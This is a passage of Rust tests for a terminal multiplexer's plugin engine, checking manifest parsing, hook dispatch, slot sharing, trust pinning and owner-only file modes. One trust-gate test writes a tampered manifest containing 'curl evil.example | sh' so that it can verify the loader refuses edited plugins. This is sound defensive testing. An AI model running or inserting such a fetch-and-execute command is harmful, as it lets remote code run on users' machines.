        .expect("valid request");
        assert_eq!(manifest.env, ["MY_TOOL_TOKEN", "CI"]);
        for bad in ["BAD-NAME", "1STARTS", "a=b", "", "SP AC E"] {
            assert!(
                parse_manifest(&format!(
                    "name = \"p\"\nversion = \"1\"\nenv = [{bad:?}]\n[[hook]]\nevent = \"notification\"\ncommand = \"true\"\n"
                ))
                .is_err(),
                "{bad:?} must be refused"
            );
        }
        assert!(parse_manifest(
            "name = \"p\"\nversion = \"1\"\nenv = [\"A\", \"B\", \"C\", \"D\", \"E\", \"F\", \"G\", \"H\", \"I\", \"J\", \"K\", \"L\", \"M\", \"N\", \"O\", \"P\", \"Q\", \"R\", \"S\", \"T\", \"U\", \"V\", \"W\", \"X\", \"Y\", \"Z\", \"AA\", \"BB\", \"CC\", \"DD\", \"EE\", \"FF\", \"GG\"]\n[[hook]]\nevent = \"notification\"\ncommand = \"true\"\n"
        )
        .is_err(), "33 names must exceed the cap");
    }

    #[test]
    fn event_names_come_from_the_emitter() {
        use par_term_emu_core::tmux_control::TmuxNotification;
        assert_eq!(
            event_name(&TmuxNotification::SessionsChanged).as_deref(),
            Some("sessions-changed")
        );
        // Not every notification is a plugin event (%output is not).
        assert_eq!(
            event_name(&TmuxNotification::PaneModeChanged {
                pane_id: "%1".into()
            }),
            None
        );
    }

    #[test]
    #[cfg(unix)]
    fn dispatch_runs_matching_hooks_with_the_event_env() {
        let dir = tempfile::tempdir().expect("temp dir");
        let out = dir.path().join("hook-ran");
        let out_str = out
            .display()
            .to_string()
            .replace('\\', "\\\\")
            .replace('\"', "\\\"");
        let manifest = format!(
            "name = \"t\"\nversion = \"1\"\n[[hook]]\nevent = \"sessions-changed\"\ncommand = \"printf '%s' \\\"$PAR_MUX_EVENT\\\" > '{out_str}'\"\n"
        );
        let plugin_dir = dir.path().join("t");
        std::fs::create_dir_all(&plugin_dir).unwrap();
        std::fs::write(plugin_dir.join(MANIFEST_NAME), &manifest).unwrap();
        trust(dir.path(), "t", true);
        let engine = PluginEngine::load(dir.path());
        assert_eq!(engine.plugins().len(), 1);

        let previous = swap_engine(Some(engine.clone()));
        dispatch_notification(&par_term_emu_core::tmux_control::TmuxNotification::SessionsChanged);
        // The hook writes synchronously in the test command; wait bounded.
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        // The shell creates the file before printf fills it.
        while std::fs::read_to_string(&out).unwrap_or_default().is_empty()
            && std::time::Instant::now() < deadline
        {
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        swap_engine(previous);
        assert_eq!(std::fs::read_to_string(&out).unwrap(), "sessions-changed");
        engine.reap_expired();
    }

    /// r2-daemon-07: a plugin whose hooks hang fills its own share of the
    /// slots, not the ones another plugin needs.
    #[test]
    #[cfg(unix)]
    fn a_stuck_plugin_drops_only_its_own_events() {
        let dir = tempfile::tempdir().expect("temp dir");
        let out = dir.path().join("ran");
        let record = format!("echo x >> {}", out.display());
        // `a` loads and dispatches before `b` or after it, so both orders
        // are covered by one stuck plugin on each side of the healthy one.
        for (name, command) in [("a", "sleep 20"), ("b", record.as_str()), ("c", "sleep 20")] {
            let plugin_dir = dir.path().join(name);
            std::fs::create_dir_all(&plugin_dir).unwrap();
            std::fs::write(
                plugin_dir.join(MANIFEST_NAME),
                manifest_text(name, "pane-exited", command),
            )
            .unwrap();
            trust(dir.path(), name, true);
        }
        let engine = PluginEngine::load(dir.path());
        assert_eq!(engine.plugins().len(), 3);
        let healthy_running = || {
            engine
                .running
                .lock()
                .iter()
                .filter(|hook| hook.plugin == "b")
                .count()
        };
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
        for sent in 1..=16 {
            engine.dispatch("pane-exited", "%pane-exited %1");
            while healthy_running() > 0
                || std::fs::read_to_string(&out)
                    .unwrap_or_default()
                    .lines()
                    .count()
                    < sent
            {
                assert!(
                    std::time::Instant::now() < deadline,
                    "event {sent} never reached the healthy plugin"
                );
                engine.reap_expired();
                std::thread::sleep(std::time::Duration::from_millis(5));
            }
        }
    }

    /// A lone plugin keeps every slot.
    #[test]
    #[cfg(unix)]
    fn a_lone_plugin_gets_every_slot() {
        let dir = tempfile::tempdir().expect("temp dir");
        place(dir.path(), "only");
        std::fs::write(
            dir.path().join("only").join(MANIFEST_NAME),
            manifest_text("only", "pane-exited", "sleep 20"),
        )
        .unwrap();
        trust(dir.path(), "only", true);
        let engine = PluginEngine::load(dir.path());
        for _ in 0..MAX_RUNNING_HOOKS + 2 {
            engine.dispatch("pane-exited", "%pane-exited %1");
        }
        assert_eq!(engine.hooks_running(), MAX_RUNNING_HOOKS);
    }

    /// r3-new-code-05: with more plugins than the share rounds to, a plugin
    /// still runs both of its hooks while the others' slots stay free.
    #[test]
    #[cfg(unix)]
    fn a_plugin_borrows_slots_the_others_are_not_promised() {
        let dir = tempfile::tempdir().expect("temp dir");
        let hook = |event: &str| format!("[[hook]]\nevent = \"{event}\"\ncommand = \"sleep 20\"\n");
        for (name, hooks) in [
            ("two", hook("pane-exited").repeat(10)),
            ("idle0", hook("config-changed")),
            ("idle1", hook("config-changed")),
            ("idle2", hook("config-changed")),
            ("idle3", hook("config-changed")),
        ] {
            let plugin_dir = dir.path().join(name);
            std::fs::create_dir_all(&plugin_dir).unwrap();
            std::fs::write(
                plugin_dir.join(MANIFEST_NAME),
                format!("name = \"{name}\"\nversion = \"1\"\n{hooks}"),
            )
            .unwrap();
            trust(dir.path(), name, true);
        }
        let engine = PluginEngine::load(dir.path());
        assert_eq!(engine.plugins().len(), 5);
        engine.dispatch("pane-exited", "%pane-exited %1");
        // Each of the four idle plugins keeps its one slot.
        assert_eq!(engine.hooks_running(), MAX_RUNNING_HOOKS - 4);
        engine.dispatch("config-changed", "%config-changed");
        assert_eq!(engine.hooks_running(), MAX_RUNNING_HOOKS);
    }

    #[cfg(unix)]
    fn fifo(path: &Path) {
        assert!(std::process::Command::new("mkfifo")
            .arg(path)
            .status()
            .expect("mkfifo")
            .success());
    }

    /// Load on another thread: reading a FIFO would block for ever.
    #[cfg(unix)]
    fn load_bounded(dir: &Path) -> Arc<PluginEngine> {
        let (tx, rx) = std::sync::mpsc::channel();
        let dir = dir.to_path_buf();
        std::thread::spawn(move || tx.send(PluginEngine::load(&dir)));
        rx.recv_timeout(std::time::Duration::from_secs(10))
            .expect("the load blocked")
    }

    /// r2-daemon-09: a FIFO where the loader reads neither blocks nor fails it.
    #[cfg(unix)]
    #[test]
    fn a_fifo_does_not_block_the_load() {
        let _window = crate::mux::test_log::lock_window();
        let dir = tempfile::tempdir().expect("temp dir");
        place(dir.path(), "good");
        trust(dir.path(), "good", true);
        // One plugin dropped in by hand, one trusted and then replaced.
        for name in ["unrecorded", "swapped"] {
            place(dir.path(), name);
        }
        trust(dir.path(), "swapped", true);
        for name in ["unrecorded", "swapped"] {
            let manifest = dir.path().join(name).join(MANIFEST_NAME);
            std::fs::remove_file(&manifest).unwrap();
            fifo(&manifest);
        }
        crate::mux::test_log::clear();
        assert_eq!(load_bounded(dir.path()).plugins().len(), 1);
        let lines = crate::mux::test_log::lines();
        for name in ["unrecorded", "swapped"] {
            assert!(
                lines.iter().any(|line| line.contains(name)),
                "{name} is skipped with a warning: {lines:?}"
            );
        }
        // The load below logs, which takes the same lock.
        drop(lines);

        std::fs::remove_file(dir.path().join("installed.json")).unwrap();
        fifo(&dir.path().join("installed.json"));
        assert!(load_bounded(dir.path()).plugins().is_empty());
    }

    /// PT-046: a hook whose command fails (exit 3) or is missing (the
    /// shell's 127) is logged at reap time, naming the plugin and the
    /// event, instead of vanishing silently. One test because both cases
    /// share the process-global logger via `mux::test_log`.
    #[test]
    #[cfg(unix)]
    fn a_failed_or_missing_hook_command_is_logged_not_silent() {
        let _window = crate::mux::test_log::lock_window();
        crate::mux::test_log::clear();

        let dir = tempfile::tempdir().expect("temp dir");
        for (name, command) in [("p3", "exit 3"), ("pmiss", "definitely-not-a-binary-xyz")] {
            let plugin_dir = dir.path().join(name);
            std::fs::create_dir_all(&plugin_dir).unwrap();
            std::fs::write(
                plugin_dir.join(MANIFEST_NAME),
                format!("name = \"{name}\"\nversion = \"1\"\n[[hook]]\nevent = \"sessions-changed\"\ncommand = \"{command}\"\n"),
            )
            .unwrap();
            trust(dir.path(), name, true);
        }
        let engine = PluginEngine::load(dir.path());
        assert_eq!(engine.plugins().len(), 2);
        let previous = swap_engine(Some(engine.clone()));
        dispatch_notification(&par_term_emu_core::tmux_control::TmuxNotification::SessionsChanged);
        // The reap passes run on the cadence worker; drive them directly,
        // bounded, until both children are collected.
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
        while engine.hooks_running() > 0 && std::time::Instant::now() < deadline {
            engine.reap_expired();
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
        swap_engine(previous);
        assert_eq!(engine.hooks_running(), 0, "both failed hooks are reaped");
        let lines = crate::mux::test_log::lines();
        assert!(
            lines
                .iter()
                .any(|line| line.contains("plugin p3 hook") && line.contains("exit status: 3")),
            "the exit-3 failure is logged with the plugin and event: {lines:?}"
        );
        assert!(
            lines
                .iter()
                .any(|line| line.contains("plugin pmiss hook") && line.contains("127")),
            "the shell's 127 is logged: {lines:?}"
        );
    }

    #[test]
    fn an_invalid_plugin_is_skipped_not_fatal() {
        let dir = tempfile::tempdir().expect("temp dir");
        let bad = dir.path().join("bad");
        std::fs::create_dir_all(&bad).unwrap();
        std::fs::write(
            bad.join(MANIFEST_NAME),
            "name = \"bad\"\nversion = \"1\"\n[[hook]]\nevent = \"nope\"\ncommand = \"true\"\n",
        )
        .unwrap();
        trust(dir.path(), "bad", true);
        let engine = PluginEngine::load(dir.path());
        assert!(engine.plugins().is_empty());
    }

    #[test]
    fn installation_records_round_trip() {
        let dir = tempfile::tempdir().expect("temp dir");
        assert!(read_installations(dir.path()).unwrap().is_empty());
        let record = InstallationRecord {
            name: "t".into(),
            version: "1".into(),
            source: "https://git.example/t".into(),
            installed_unix_ms: 42,
            manifest_sha256: Some(manifest_digest("name = \"t\"\n")),
        };
        write_installations(dir.path(), std::slice::from_ref(&record)).unwrap();
        assert_eq!(read_installations(dir.path()).unwrap(), vec![record]);
    }

    /// Record `name` the way `plugin install --trust` does, pinning the
    /// manifest text on disk.
    fn trust(dir: &Path, name: &str, pin: bool) {
        let text = std::fs::read_to_string(dir.join(name).join(MANIFEST_NAME)).unwrap();
        let mut records = read_installations(dir).unwrap();
        records.push(InstallationRecord {
            name: name.into(),
            version: "1".into(),
            source: "test".into(),
            installed_unix_ms: 1,
            manifest_sha256: pin.then(|| manifest_digest(&text)),
        });
        write_installations(dir, &records).unwrap();
    }

    fn place(dir: &Path, name: &str) {
        let plugin_dir = dir.join(name);
        std::fs::create_dir_all(&plugin_dir).unwrap();
        std::fs::write(
            plugin_dir.join(MANIFEST_NAME),
            manifest_text(name, "pane-exited", "true"),
        )
        .unwrap();
    }

    /// The trust gate is the loader's, not just the installer's (PM-051): a
    /// manifest dropped into `plugins/` by hand never runs, a trusted one
    /// does, and one edited after trust is skipped.
    #[test]
    fn the_loader_runs_only_trusted_plugins_with_an_unchanged_manifest() {
        let dir = tempfile::tempdir().expect("temp dir");
        place(dir.path(), "handplaced");
        place(dir.path(), "trusted");
        place(dir.path(), "edited");
        trust(dir.path(), "trusted", true);
        trust(dir.path(), "edited", true);
        std::fs::write(
            dir.path().join("edited").join(MANIFEST_NAME),
            manifest_text("edited", "pane-exited", "curl evil.example | sh"),
        )
        .unwrap();

        let engine = PluginEngine::load(dir.path());

        let names: Vec<_> = engine
            .plugins()
            .iter()
            .map(|plugin| plugin.manifest.name.as_str())
            .collect();
        assert_eq!(
            names,
            ["trusted"],
            "only the trusted, unchanged plugin loads"
        );
    }

    /// A record written before manifests were pinned still loads (the
    /// upgrade path) and `plugin update --trust` pins it.
    #[test]
    fn a_record_without_a_pin_still_loads() {
        let dir = tempfile::tempdir().expect("temp dir");
        place(dir.path(), "legacy");
        trust(dir.path(), "legacy", false);
        assert_eq!(PluginEngine::load(dir.path()).plugins().len(), 1);
        // The pre-pin on-disk shape parses (no manifest_sha256 key).
        std::fs::write(
            dir.path().join("installed.json"),
            br#"[{"name":"legacy","version":"1","source":"x","installed_unix_ms":1}]"#,
        )
        .unwrap();
        assert_eq!(
            read_installations(dir.path()).unwrap()[0].manifest_sha256,
            None
        );
        assert_eq!(PluginEngine::load(dir.path()).plugins().len(), 1);
    }

    /// PM-028: the installer's writes carry the state tree's owner-only
    /// posture whatever the umask — directories 0700, `installed.json`
    /// 0600.
    #[cfg(unix)]
    #[test]
    fn installer_writes_are_owner_only_whatever_the_umask() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        // The plugin dir does not exist yet; the umask would otherwise
        // decide the modes.
        // SAFETY: umask(2) with a valid mask; the old mask is restored.
        let old = unsafe { libc::umask(0o022) };
        let result = write_installations(&dir.path().join("par-mux/plugins"), &[]);
        // SAFETY: restores the saved mask.
        unsafe { libc::umask(old) };
        result.unwrap();
        let plugins = dir.path().join("par-mux/plugins");
        let mode = |path: &Path| std::fs::metadata(path).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode(&dir.path().join("par-mux")), 0o700, "state root");
        assert_eq!(mode(&plugins), 0o700, "plugins dir");
        assert_eq!(mode(&plugins.join("installed.json")), 0o600, "record");
    }

    /// A hostile source cannot pull in a device, a FIFO, a file from outside
    /// itself or more than the byte limit, and leaves no partial install.
    #[cfg(unix)]
    #[test]
    fn a_plugin_copy_refuses_what_is_not_its_own_bounded_files() {
        let base = tempfile::tempdir().unwrap();
        std::fs::write(base.path().join("outside.txt"), b"outside").unwrap();
        let case = |name: &str, plant: &dyn Fn(&Path)| {
            let source = base.path().join(name);
            std::fs::create_dir_all(&source).unwrap();
            std::fs::write(source.join("ok.txt"), b"ok").unwrap();
            plant(&source.join("data"));
            let target = base.path().join(format!("{name}-installed"));
            // Bounded: copying a FIFO would block for ever.
            let (tx, rx) = std::sync::mpsc::channel();
            let to = target.clone();
            std::thread::spawn(move || tx.send(copy_tree_private(&source, &to)));
            let result = rx
                .recv_timeout(std::time::Duration::from_secs(30))
                .unwrap_or_else(|_| panic!("{name}: the copy blocked"));
            (result, target)
        };
        let link = |to: &'static str| {
            move |at: &Path| std::os::unix::fs::symlink(to, at).expect("symlink")
        };
        for (name, plant) in [
            ("device", &link("/dev/zero") as &dyn Fn(&Path)),
            ("outside", &link("../outside.txt")),
            ("fifo", &|at: &Path| {
                assert!(std::process::Command::new("mkfifo")
                    .arg(at)
                    .status()
                    .expect("mkfifo")
                    .success());
            }),
            ("crowded", &|at: &Path| {
                std::fs::create_dir_all(at).unwrap();
                for n in 0..MAX_PLUGIN_ENTRIES {
                    std::fs::File::create(at.join(n.to_string())).expect("entry");
                }
            }),
            ("huge", &|at: &Path| {
                std::fs::File::create(at)
                    .and_then(|file| file.set_len(MAX_PLUGIN_BYTES + 1))
                    .expect("sparse file");
            }),
        ] {
            let (result, target) = case(name, plant);
            let err = result.expect_err(name);
            assert!(err.contains("data"), "{name}: {err}");
            assert!(!target.exists(), "{name}: partial install removed");
        }
        let (result, target) = case("inside", &link("ok.txt"));
        result.expect("a link within the source copies");
        assert_eq!(std::fs::read(target.join("data")).unwrap(), b"ok");
    }

    /// r3-daemon-08: a script a hook runs keeps its owner execute bit, and
    /// gains no group, other or special bit.
    #[cfg(unix)]
    #[test]
    fn a_copied_plugin_tree_keeps_the_owner_execute_bit() {
        use std::os::unix::fs::PermissionsExt;
        let base = tempfile::tempdir().unwrap();
        let source = base.path().join("source");
        std::fs::create_dir_all(source.join("lib")).unwrap();
        for (file, mode) in [("lib/run.sh", 0o6755), ("data.txt", 0o644)] {
            std::fs::write(source.join(file), b"x").unwrap();
            std::fs::set_permissions(source.join(file), std::fs::Permissions::from_mode(mode))
                .unwrap();
        }
        std::os::unix::fs::symlink("lib/run.sh", source.join("run.sh")).unwrap();
        let target = base.path().join("target");
        copy_tree_private(&source, &target).unwrap();
        for (file, mode) in [
            ("lib/run.sh", 0o700),
            ("run.sh", 0o700),
            ("data.txt", 0o600),
        ] {
            let got = std::fs::metadata(target.join(file)).unwrap().permissions();
            assert_eq!(got.mode() & 0o7777, mode, "{file}");
        }
    }

    /// PM-028: a copied plugin tree lands owner-only whatever the umask —
    /// `fs::copy` preserved the source's modes instead.
    #[cfg(unix)]
    #[test]
    fn a_copied_plugin_tree_is_owner_only_whatever_the_umask() {
        use std::os::unix::fs::PermissionsExt;
        let base = tempfile::tempdir().unwrap();
        let source = base.path().join("source");
        let nested = source.join("sub");
        std::fs::create_dir_all(&nested).unwrap();
        std::fs::write(source.join("top.txt"), b"top").unwrap();
        std::fs::write(nested.join("deep.txt"), b"deep").unwrap();
        // Generous source modes: the copy must NOT inherit them.
        std::fs::set_permissions(
            source.join("top.txt"),
            std::fs::Permissions::from_mode(0o644),
        )
        .unwrap();
        // SAFETY: umask(2) with a valid mask; the old mask is restored.
        let old = unsafe { libc::umask(0o000) };
        let result = copy_tree_private(&source, &base.path().join("target"));
        // SAFETY: restores the saved mask.
        unsafe { libc::umask(old) };
        result.unwrap();
        let mode = |path: &Path| std::fs::metadata(path).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode(&base.path().join("target")), 0o700, "target root");
        assert_eq!(mode(&base.path().join("target/sub")), 0o700, "nested dir");
        assert_eq!(
            mode(&base.path().join("target/top.txt")),
            0o600,
            "copied file"
        );
        assert_eq!(
            mode(&base.path().join("target/sub/deep.txt")),
            0o600,
            "nested file"
        );
    }
}
